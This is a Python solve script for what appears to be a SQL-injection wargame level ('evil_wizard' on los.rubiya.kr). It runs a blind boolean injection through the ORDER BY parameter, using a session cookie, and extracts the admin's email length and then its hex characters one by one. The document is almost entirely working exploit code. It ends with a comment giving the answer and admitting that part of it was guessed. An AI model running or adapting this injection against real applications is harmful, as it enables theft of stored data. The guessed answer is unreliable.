import requests
from urllib.parse import quote
import string

url = "https://los.rubiya.kr/chall/evil_wizard_32e3d35835aa4e039348712fb75169ad.php"

def req(order):
    res = requests.get(f'{url}?order={quote(order)}', cookies={'PHPSESSID': '6tpqi89iuquoqb8ec50292dv69'})
    return res.text

def leak(payload):
    resp = req(f"(id='admin' and {payload}) DESC")
    return resp.index("admin") < resp.index('rubiya')

length = 0

while True:
    print("Trying:", length)

    if leak(f'length(email)={length}'):
        print("Length:", length)
        break

    length += 1

charset = string.digits + string.ascii_lowercase
email = ''

while len(email) < length:
    for char in charset:
        print("Trying:", char, '|', email)

        if leak(f"hex(email) like '{email}{char}%'"):
            email += char
            break

email = bytes.fromhex(email).decode()

print("Email:", email)

# aasup3r_secure_email@emai1.com
# lowk guess the second part idk how ts works